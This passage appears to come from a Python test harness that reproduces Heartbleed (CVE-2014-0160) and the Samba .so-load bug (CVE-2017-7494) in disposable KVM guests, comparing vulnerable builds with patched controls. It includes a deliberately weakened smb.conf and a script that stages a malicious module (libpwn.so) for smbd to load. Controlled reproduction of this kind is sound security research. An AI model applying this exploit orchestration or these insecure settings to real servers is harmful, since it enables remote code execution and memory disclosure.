            self.assertIn(b"UP=1", view,
                          f"the daemon never served the ClientHello: {view[:140]!r}")
            self.assertIn(b"N3=", view, "the client did not publish N3")
        self.record("p4_positive_control_serving", positive_control=True,
                    note="the compiled pinned client round-trips the ClientHello "
                         "against s_server on the guest loopback and publishes "
                         "UP=1 on both principals")

    def test_heartbeat_read_overrun_leaks_process_memory(self):
        evidence = []
        for instance in [self.a, self.b]:
            self.enable(instance)
            view = self.wait_evidence(instance)
            self.assertIn(b"N3=", view, "the client did not publish N3")
            self.assertGreater(int(view[view.index(b"N3=") + 3:
                                         view.index(b"N3=") + 12].split()[0]), 60,
                               "the heartbeat reply was empty: "
                               f"{view[:200]!r}")
            self.assertIn(P4_SECRET_MARKER, view,
                          "the heartbeat did not leak the seeded record buffer: "
                          f"{view[:200]!r}")
            evidence.append(dict(principal=instance[1].principal, hit=True,
                                 view=view.decode(errors="replace")[:160]))
        self.record("p4_cve_2014_0160_leak",
                    exploit_result="SUCCEEDED", evidence=evidence,
                    note="the heartbeat copy overruns the record buffer and "
                         "leaks the previous connection's secret (CVE-2014-0160): "
                         "pinned transaction bytes, guest loopback wire, host-read "
                         "sentinel channel")


class P4ControlTests(P4Base):
    root_key = "openssl-1.0.1g"

    def test_positive_control_probes_serving_too(self):
        self.enable(self.a)
        view = self.wait_evidence(self.a)
        self.assertIn(b"UP=1", view,
                      f"the control daemon never served: {view[:120]!r}")
        self.record("p4_control_positive", positive_control=True)

    def test_identical_heartbeat_transaction_leaks_nothing(self):
        attempts = []
        for instance in [self.a, self.b]:
            self.enable(instance)
            view = self.wait_evidence(instance)
            self.assertNotIn(P4_SECRET_MARKER, view,
                             "the fixed daemon leaked the record buffer: "
                             f"{view[:200]!r}")
            attempts.append(dict(principal=instance[1].principal, hit=False))
        self.record("p4_patched_control_no_leak",
                    exploit_result="FAILED",
                    note="identification claim holds: same pinned bytes, the "
                         "fixed heartbeat echoes only its request (no overrun)",
                    attempts=attempts)


def transaction_images_p4(key):
    """Build the pinned openssl for `key` and pack the P4 scenario image."""
    build_p4_openssl.main(key)
    report = issue_212.read_report(build_p4_openssl.REPORT)
    if report["outcome"] != "OBTAINED":
        print(json.dumps(dict(scenario="P4", artifact=key,
                              replacement=report["outcome"],
                              reason=report.get("reason", ""))))
        return None, '', 0, dict()
    staged = Path(report["staged"])
    launch.require(staged.is_file(), f"the staged openssl is missing: {staged}")
    libs = report.get("library_paths", {})
    # The self-signed serving pair is generated with the SAME staged binary
    # on the runner (Linux; the whole bundle is X-PLATFORM-gated earlier),
    # so the guest needs no config to serve its own key.
    reqconf = tempfile.NamedTemporaryFile("w", suffix="-req.cnf", delete=False)
    reqconf.write("[req]\nprompt = no\ndistinguished_name=dn\n[dn]\nCN=sovereign-p4\n")
    reqconf.close()
    keyf = DEST / f"p4-{key}-k.pem"
    certf = DEST / f"p4-{key}-c.pem"
    txdir = tempfile.mkdtemp(prefix="p4-tx-")
    Path(txdir, "p4-hello.bin").write_bytes(P4_CLIENT_HELLO)
    Path(txdir, "p4-seed.bin").write_bytes(P4_SECRET_RECORD)
    Path(txdir, "p4-hb.bin").write_bytes(P4_HB_TXN)
    armsh = tempfile.NamedTemporaryFile("w+b", suffix="-p4-arm", delete=False)
    armsh.write(P4_RUN_SH)
    armsh.close()
    req = subprocess.run([str(staged), "req", "-x509", "-newkey", "rsa:1024",
                          "-nodes", "-config", reqconf.name, "-keyout", str(keyf),
                          "-out", str(certf), "-days", "3", "-batch"],
                         check=False, capture_output=True, text=True)
    if not certf.is_file() or not keyf.is_file():
        raise RuntimeError(f"openssl req failed rc={req.returncode}: {req.stderr[-800:]}")
    libraries = [{"destination": f"lib/{name}", "source": str(libs[name]),
                  "sha256": sha}
                 for name, sha in report.get("libraries", {}).items()]
    payloads = issue_212.image_payloads(
        ("etc/p4-c.pem", str(certf)),
        ("etc/p4-k.pem", str(keyf)),
        ("etc/p4-hello.bin", str(Path(txdir, "p4-hello.bin"))),
        ("etc/p4-seed.bin", str(Path(txdir, "p4-seed.bin"))),
        ("etc/p4-hb.bin", str(Path(txdir, "p4-hb.bin"))),
        ("bin/p4client", str(DEST / "p4-client")),
        ("etc/p4-arm.sh", str(armsh.name)),
        ("bin/sh", str(launch.ASSETS / "image-busybox")),
    )
    manifest = dict(
        interpreter=str(staged),
        libraries=libraries,
        payloads=payloads,
        interpreter_destination="bin/openssl",
    )
    root = issue_212.pack_image("p4", key, report, manifest)
    return (root, report["binary_sha256"], len(payloads),
            dict(libraries={name: sha for name, sha in
                             report.get("libraries", {}).items()}))


# --- P6 (CVE-2017-7494, Samba is_known_pipename arbitrary .so load) ----------
# Imported from the jessie archive: samba 2:4.2.14+dfsg-0+deb8u5 vulnerable
# / 2:4.2.14+dfsg-0+deb8u6 (DSA-3860-1) fixed, the same source pair. The
# original stretch 4.5.12 pair was patched-vs-patched for this CVE (the
# upstream fix commit 02a76d86db "Refuse to open pipe names with / inside"
# rides in the 4.5.12 release tag — stretch never shipped a vulnerable
# samba), which the import lane byte-gates per leg. The published CVE path:
# an SMB client tree-connects to IPC$ and opens a named pipe whose name is
# an absolute FILE path (the bare leading-'/' form — nt_open_pipe strips
# leading backslashes, and IS_IPC dispatches every ntcreateX as a pipe
# open, so the \PIPE\ prefix is neither required nor harmless); the
# vulnerable smb_probe_module takes the do_smb_load_module absolute-path
# dlopen branch (the module's samba_init_module proves execution via the
# sentinel), while the patched build refuses path-bearing pipe names. The
# client is the compiled P4-pattern instrument
# (scripts/kvm/p6client.c built by build_p6_module.py — the fixture wire
# lossifies binary replies), staged with the module compiled -nostdlib.
import import_p6_samba
import build_p6_module

P6_DAEMON_ON = b"daemon-on /bin/sh /etc/p6-arm.sh"


def try_keep(keep, line):
    """One bounded console-line keep filter (the ServiceBase rule)."""
    import re as _re
    return (_re.search(b"SOVEREIGN_212 done", line) is not None
            or (_re.search(keep, line, _re.I) is not None))
# The lab smb.conf: NT1-only (the published SMB1 transaction shape), guest
# mapping on, every mutable directory pointed under /scratch (the read-only
# guest root has no /var state), printing/spoolds disabled.
P6_SMB_CONF = b"""[global]
netbios name = p6host
workgroup = WORKGROUP
server string = p6 lab
interfaces = 127.0.0.1
bind interfaces only = yes
smb ports = 445
server max protocol = NT1
server min protocol = NT1
log level = 5 auth:5 passdb:5
log file = /scratch/p6-log
max log size = 1000
lock directory = /scratch/p6-lock
state directory = /scratch/p6-state
cache directory = /scratch/p6-cache
pid directory = /scratch/p6-pid
private dir = /scratch/p6-private
smb passwd file = /scratch/p6-smbpasswd
passdb backend = tdbsam
map to guest = Bad User
guest account = nobody
load printers = no
printing = bsd
printcap name = /dev/null
disable spoolss = yes
ntlm auth = yes
# the plain null-session client (no NTLMSSP) needs plaintext acceptance -
# a default encrypt-passwords smbd drops the one-byte password on the floor
# before auth ever runs (run 23: connection closed, empty P6G)
encrypt passwords = no
# the server CLOSED the plain setup twice (runs 23/24, identical) - name a
# candidate closer: signing enforcement on the unsigned session
server signing = disabled
coredump directory = /scratch/p6-cores
ncalrpc dir = /scratch/p6-ncalrpc
[ipc$]
path = /scratch/p6-ipc
guest ok = yes
read only = yes
fstype = IPC
[share]
path = /scratch/share
guest ok = yes
read only = no
browseable = yes
# the anonymous/guest token denied even reads on a 0777 dir (runs 70-95):
# force the file operations onto root
force user = root
# runs 116-126: the anonymous vuid is pinned write-denied (W0 with FILE_
# WRITE_DATA opened, the writeX answered ACCESS_DENIED, and FILE_GENERIC_
# WRITE was denied at the open) - admin users bypasses share ACLs entirely
admin users = root
"""
# The arm wrapper: the staging of the module at /scratch/share is the
# harness stand-in for the CVE's attacker upload step (a writable-share
# upload; documented, not hidden). The console keeps smbd's stderr.
P6_RUN_SH = b"""#!/bin/sh
# the arm script's stdout rides the daemon-peek channel (run 14: only
# SBD-ERR reached the harness) - every diagnostic is routed to
# /dev/console with a kept marker so the harness console actually
# carries it
echo p6-step0-arm > /dev/console
# run 124: touch the sentinel EMPTY at arm start so a missing-vs-oversize
# read failure can only ever mean oversize (the 1!=0 disambiguator)
: > /scratch/rce-sentinel
mkdir -p /scratch/share /scratch/p6-tmp /scratch/p6-ipc /scratch/p6-cores /scratch/p6-ncalrpc /scratch/p6-lock /scratch/p6-state /scratch/p6-cache /scratch/p6-pid /scratch/p6-private
# the guest session is nobody (65534); the file create was denied
# (C0000022) - open ONLY the three share dirs: the other /scratch dirs
# pass smbd's STRICT dir checks (mode-0700 self-owned) and the blanket
# chmod 0777 (run 63) made every one of them 'mkdir failed' at startup
chmod 0777 /scratch/share /scratch/p6-tmp /scratch/p6-ipc
rm -f /scratch/share/libpwn.so
cp /bin/libpwn.so /scratch/share/libpwn.so 2>/scratch/cp.err
echo "$?" > /scratch/cp.rc
stat -c %s /scratch/share/libpwn.so > /scratch/cp.im
df -k /scratch/share | tail -1 | cut -c1-30 > /scratch/cp.df
# run 109: the file is ALREADY 0 at the client (F=0) - the zeroing window
# is cp..sleep; three checkpoints (post-diag, pre-smbd, post-sleep) split it
:
# run 102's verdict: the dlopen RAN and failed 'file too short' - publish
# both sizes (byte-exactness evidence: the staged binary vs the share copy)
echo "p6s-S $(stat -c %s /bin/libpwn.so /scratch/share/libpwn.so 2>&1 | tr '\n' ' ' | cut -c1-40)" > /dev/console
# one-run diagnostics: the compiled module dir (the runtime dlopens live
# under a path the read-only inventory cannot host), and what the flat
# staging actually contains for the module namespaces
echo p6s-START > /dev/console
/bin/smbd -b > /scratch/p6b.txt 2>&1
grep -iE "MODULE|DIR|SHARE" /scratch/p6b.txt | sed 's/^/p6b /' > /dev/console
ls /lib | grep -iE "tdbsam|smbpasswd|guest|auth_|vfs_|charset" | sed 's/^/p6l /' > /dev/console
stat -c %s /scratch/share/libpwn.so > /scratch/sz2
echo p6s-MID > /dev/console
# -F -S: foreground, log to stdout - the startup failure (run 14:
# SBD-ERR=exited:1 with a silent console) cannot hide its message a
# second time
# the auto-added IPC\$ share takes path = tmpdir() = /tmp (lib/util/util.c
# reads the environment first) - the guest has no /tmp, so fix it here
TMPDIR=/scratch/p6-tmp /bin/smbd -s /etc/p6.conf -F -S > /scratch/smbd.log 2>&1 &
sleep 2
stat -c %s /scratch/share/libpwn.so > /scratch/sz3
# the level-5 p6e flood monopolized the 12-line console window (runs 57+ kept
# only it, burying the p6j narratives) - removed
# the graded failure path ships only the sentinel view (runs 21/22: the
# auth console lines never reached it) - the auth verdict rides IN the
# sentinel, appended after the client's own publication
# the diagnostics only ride a FAILURE exit - on success the UP line alone
# must stay inside the 128-byte read cap (run 69: 38+108 overflowed it)
# the run 82 realization: the X-miss exits ZERO (UP=1 line published with
# X=c0000034) so failure-gated diagnostics never ran - unconditional now;
# the whole sentinel publication stays within the 128-byte read cap
# (mode 25 + client line ~35-58 + P6K 44 <= 127)
stat -c %s /scratch/share/libpwn.so > /scratch/sz4
/bin/p6client
grep -c SMBntcreateX /scratch/smbd.log > /dev/console
echo p6j-COUNT > /dev/console
grep -E "Opening pipe|not a registered pipe|loaded dynamically|did not register|Probing module|Error loading module|Unable to find|Module '.*' loaded|initialization failed" /scratch/smbd.log 2>/dev/null | tail -6 | sed 's/^/p6n /' > /dev/console
printf 'P6K ' >> /scratch/rce-sentinel
# run 103: the p6s-S console line drowned in the 12-line keep window - the
# byte sizes ride the SENTINEL instead (B=image payload, C=share copy; the
# loader verdict itself rides the p6n console lines, run 102)
cp /bin/libpwn.so /scratch/share/libpwn.sek
# run 123: the report must stay under the 128-byte read cap - ONE 38-char
# smbd decision line only (runs 116-122: ACCESS_DENIED on a write through
# a force-user-root share)
# run 128: init returned 0 (loader accepted) but the uid record is absent -
# the module's own errno channel rides the report instead of the spent
# smbd decision line
# the module's carrier file (written at dlopen time inside smbd); the
# arm appends its content to the report - the uid oracle itself
head -c 30 /scratch/p6-loaded-uid.txt 2>/dev/null >> /scratch/rce-sentinel
printf 'M:%s ' "$(head -c 26 /scratch/p6-mod.txt 2>/dev/null)" >> /scratch/rce-sentinel
sleep 60
"""
P6_PASSWD = (b"root:x:0:0:root:/root:/bin/false\n"
             b"nobody:x:65534:65534:nobody:/nonexistent:/bin/false\n")
P6_GROUP = b"root:x:0:\nnogroup:x:65534:\n"
P6_NSSWITCH = b"passwd: files db\ngroup: files db\n"


class P6Base(P5Base):
    SUFFIX = "p6"
    console_keep = P5Base.console_keep + b"|" + b"|".join(
        [b"smbd", b"SMB", b"P6C", b"p6-step", b"p6host",
         b"p6b ", b"p6l ", b"p6e ", b"p6s-", b"p6j ", b"p6n "])
    daemon_on = P6_DAEMON_ON

    def enable(self, instance):
        # The serving/leak facts ride the client's sentinel publication; no
        # fixture wire probe exists for SMB (the transactions are guest-loopback
        # C, never host-relayed).
        try:
            self.app(instance, b"sentinel-reset")
        except Exception:
            pass
        self.assertEqual(self.app(instance, self.daemon_on), b"OK")

    def wait_evidence(self, instance, deadline_seconds=70.0):
        """Poll the sentinel channel until the client publishes its facts."""
        deadline = time.monotonic() + deadline_seconds
        last = self.sentinel(instance)
        while time.monotonic() < deadline and b"P6C" not in last:
            time.sleep(1.0)
            last = self.sentinel(instance)
        # a stage-failure publication (=F) carries no console narrative on
        # its own - the peek + kept console lines are the diagnosis, and
        # every later run needs them (runs 38-56 squeezed through the
        # 128-byte read cap instead)
        if b"P6C" not in last or last.startswith(b"P6C UP=0") \
                or b"=F" in last or b"X=" in last:
            # the arm's post-client greps need a moment to land on the
            # console before this read (the client publishes, exits, THEN
            # the arm streams the narrative)
            time.sleep(2.5)
            last = self.sentinel(instance)
            last += b" SBD-ERR=" + self.app(instance, b"daemon-peek")[:120]
            # the daemon's own stderr (smbrt console lines) as bounded
            # evidence, the ServiceBase pattern
            try:
                text = (launch.OUTPUT / f"{instance[0].name}.log").read_bytes()
                keep = self.console_keep
                lines = [line for line in text.splitlines()
                         if line.isascii() and try_keep(keep, line)]
                last += b" CONSOLE=" + b"/".join(
                    line[-120:] for line in lines[-12:])
            except Exception:
                pass
        return last


class P6VulnerableTests(P6Base):
    root_key = "samba-4.2.14-jessie"

    def test_positive_control_serves_the_known_pipe(self):
        for instance in [self.a, self.b]:
            self.enable(instance)
            view = self.wait_evidence(instance)
            self.assertIn(b"UP=1", view,
                          f"the client never ran its chain: {view[:160]!r}")
            self.assertIn(b"K=0", view,
                          "the file create on the writable share never "
                          f"succeeded: {view[:160]!r}")
        self.record("p6_positive_control_file_create", positive_control=True,
                    note="the compiled pinned client completes negotiate, "
                         "anonymous session setup, IPC$ tree connect, a "
                         "writable-share tree connect and a file create on "
                         "the guest loopback (UP/K=0) on both principals; "
                         "the K control moved off \PIPE\srvsvc because "
                         "smbd's named pipes only exist under the compiled "
                         "MODULESDIR the read-only root cannot host")

    def test_is_known_pipename_loads_the_uploaded_module(self):
        evidence = []
        for instance in [self.a, self.b]:
            self.enable(instance)
            view = self.wait_evidence(instance)
            self.assertIn(b"P6-loaded-uid=", view,
                          "the absolute-pipe create never loaded the module: "
                          f"{view[:200]!r}")
            self.assertIn(b"X=", view,
                          "the client never published the CVE create status: "
                          f"{view[:200]!r}")
            evidence.append(dict(principal=instance[1].principal,
                                 view=view.decode(errors="replace")[:160]))
        self.record("p6_cve_2017_7494_so_load",
                    exploit_result="SUCCEEDED", evidence=evidence,
                    note="is_known_pipename dlopen of the absolute pipe path "
                         "executes the module constructor (CVE-2017-7494); "
                         "observed host-side via the control-channel sentinel")



class P6ControlTests(P6Base):
    root_key = "samba-4.2.14-deb8u6"

    def test_positive_control_serves_the_known_pipe_too(self):
        self.enable(self.a)
        view = self.wait_evidence(self.a)
        self.assertIn(b"K=0", view,
                      f"the control daemon never served: {view[:160]!r}")
        self.record("p6_control_positive", positive_control=True)

    def test_identical_pipe_create_does_not_load(self):
        attempts = []
        for instance in [self.a, self.b]:
            self.enable(instance)
            view = self.wait_evidence(instance)
            self.assertNotIn(b"P6-loaded-uid=", view,
                             "the patched daemon loaded the module: "
                             f"{view[:200]!r}")
            attempts.append(dict(principal=instance[1].principal,
                                 view=view.decode(errors="replace")[:120]))
        self.record("p6_patched_control_no_load",
                    exploit_result="FAILED",
                    note="identity claim holds: same compiled client and "
                         "transaction bytes, the DSA-3876-1 patched build "
                         "refuses the path-bearing pipe name",
                    attempts=attempts)


def transaction_images_p6(key):
    """Import the samba deb stack for `key` and pack the P6 scenario image."""
    import_p6_samba.main('fixed' if 'deb8u6' in key else 'vulnerable')
    report = issue_212.read_report(import_p6_samba.REPORT)
    if report["outcome"] != "OBTAINED":
        print(json.dumps(dict(scenario="P6", artifact=key,
                              replacement=report["outcome"],
                              reason=report.get("reason", ""))))
        return None, '', 0, dict()
    build_p6_module.build()
    module_report = issue_212.read_report(build_p6_module.REPORT)
    if module_report["outcome"] != "OBTAINED":
        print(json.dumps(dict(scenario="P6", artifact=key,
                              replacement=module_report["outcome"],
                              reason=module_report.get("reason", ""))))
        return None, '', 0, dict()
    samba_staged = Path(report["staged"])
    launch.require(samba_staged.is_file(),
                   f"the staged smbd is missing: {samba_staged}")
    client = Path(module_report["artifacts"]["client"]["staged"])
    module_so = Path(module_report["artifacts"]["module"]["staged"])
    launch.require(client.is_file(), f"the staged client is missing: {client}")
    launch.require(module_so.is_file(),
                   f"the staged module is missing: {module_so}")
    conf = tempfile.NamedTemporaryFile("w+b", suffix="-p6.conf", delete=False)
    conf.write(P6_SMB_CONF)
    conf.close()
    armsh = tempfile.NamedTemporaryFile("w+b", suffix="-p6-arm", delete=False)
    armsh.write(P6_RUN_SH)
    armsh.close()
    passwd = tempfile.NamedTemporaryFile("w+b", suffix="-p6-passwd", delete=False)
    passwd.write(P6_PASSWD)
    passwd.close()
    group = tempfile.NamedTemporaryFile("w+b", suffix="-p6-group", delete=False)
    group.write(P6_GROUP)
    group.close()
    nsswitch = tempfile.NamedTemporaryFile("w+b", suffix="-p6-nsswitch", delete=False)
    nsswitch.write(P6_NSSWITCH)
    nsswitch.close()
    busybox = launch.ASSETS / "image-busybox"
    payloads = issue_212.image_payloads(
        ("etc/p6.conf", str(conf.name)),
        ("etc/p6-arm.sh", str(armsh.name)),
        ("etc/passwd", str(passwd.name)),
        ("etc/group", str(group.name)),
        ("etc/nsswitch.conf", str(nsswitch.name)),
        # The module is an ELF shared object: the builder accepts ELF
        # payloads only under bin/ (etc/ is for non-ELF data, run
        # 50987059917), so it rides bin/libpwn.so and the arm wrapper
        # copies it into the writable share.
        ("bin/libpwn.so", str(module_so)),
        ("bin/p6client", str(client)),
        ("bin/sh", str(busybox)),
        ("bin/mkdir", str(busybox)),
        ("bin/cp", str(busybox)),
        ("bin/sleep", str(busybox)),
        ("bin/chmod", str(busybox)),
    )
    # The import inventory mixes sonames with the interp/digest bookkeeping
    # keys (the P7 pattern); only the sonames are staged libraries, smbd is
    # the interpreter destination. The samba lane stages into
    # DEST/samba-<key>/ — NOT DEST itself (the P7 lane stages flat, this
    # one does not; run 50978306068's builder NotFound).
    staging = Path(report["staged"]).parent
    libraries = [{"destination": f"lib/{name}",
                  "source": str(staging / name),
                  "sha256": sha}
                 for name, sha in report["binaries"].items()
                 if name not in ("smbd", "interp_relocation",
                                 "source_deb_sha256")]
    for entry in libraries:
        launch.require(Path(entry["source"]).is_file(),
                       f"the staged samba closure is incomplete: "
                       f"{entry['source']} is missing")
    manifest = dict(
        interpreter=str(samba_staged),
        libraries=libraries,
        payloads=payloads,
        interpreter_destination="bin/smbd",
    )
    root = issue_212.pack_image("p6", key, report, manifest)
    return (root, report["binaries"]["smbd"], len(manifest["payloads"]),
            dict(staged_binary_sha256=report["binaries"]["smbd"],
                 source_deb_sha256=report["binaries"]["source_deb_sha256"],
                 module_sha256=module_report["artifacts"]["module"]["sha256"],
                 client_sha256=module_report["artifacts"]["client"]["sha256"],
                 closure_count=len(libraries)))


P5_CLASSES = [
    (P5VulnerableTests, "bash-4.3-base", transaction_images_p5),
    (P5ControlTests, "bash-5.1.16", transaction_images_p5),
]
CLASSES = P5_CLASSES + [
    (P7VulnerableTests, "exim-4.89-deb9u3", transaction_images_p7),
    (P7ControlTests, "exim-4.89-deb9u7", transaction_images_p7),
    (P4VulnerableTests, "openssl-1.0.1c", transaction_images_p4),
    (P4ControlTests, "openssl-1.0.1g", transaction_images_p4),
    (P6VulnerableTests, "samba-4.2.14-jessie", transaction_images_p6),
    (P6ControlTests, "samba-4.2.14-deb8u6", transaction_images_p6),
]


def main():
    launch.OUTPUT.mkdir(parents=True, exist_ok=True)
    path = launch.OUTPUT / "issue213-report.json"  # single M3 bundle: P5+P7 legs
    path.unlink(missing_ok=True)
    launch.prerequisites()
    launch.verify_assets()
    if (platform.system(), platform.machine()) != ("Linux", "x86_64"):
        raise RuntimeError("Linux x86_64 is required; records X-PLATFORM, never a skip")
    for package in ("sovereign-guest-image", "sovereign-guest-bridge"):
        subprocess.run(["cargo", "build", "--locked", "-p", package, "--bins"],
                       cwd=launch.ROOT, check=True)
    digests = {}
    replacements = {}
    plan = []
    for scenario_class, key, builder in CLASSES:
        root, sha, payload_count, extra = builder(key)
        if root is None:
            replacements[scenario_class.__name__] = dict(artifact=key,
                                                         replacement="X-BUILD/IMPORT")
            continue
        digests[key] = dict(root=root.name, binary_sha256=sha,
                            payload_count=payload_count, **extra)
        plan.append(scenario_class)
    results = {}
    for scenario_class in plan:
        names = [name for name in
                 unittest.defaultTestLoader.getTestCaseNames(scenario_class)
                 if name in vars(scenario_class)]
        result = unittest.TextTestRunner(verbosity=2).run(
            unittest.TestSuite(scenario_class(name) for name in names))
        results[scenario_class.__name__] = result.wasSuccessful()
    for name in replacements:
        results[name] = "REPLACED"
    report = dict(
        commit=subprocess.check_output(["git", "rev-parse", "HEAD"], cwd=launch.ROOT,
                                       text=True).strip(),
        images=digests,
        replaced_legs=replacements,
        scenarios=results,
        records=issue_017.OBSERVATIONS,
        scope="controlled P5 reproduction in disposable KVM guests; no runtime "
              "authority and no production admission claim",
    )
    path.write_text(json.dumps(report, indent=2) + "\n")
    print(json.dumps(dict(images=digests, scenarios=results,
                          replaced_legs=replacements)))
    executed = [ok for name, ok in results.items() if ok != "REPLACED"]
    return 0 if (executed and all(executed)) else 1


if __name__ == "__main__":
    sys.exit(main())


# ---------------------------------------------------------------------------
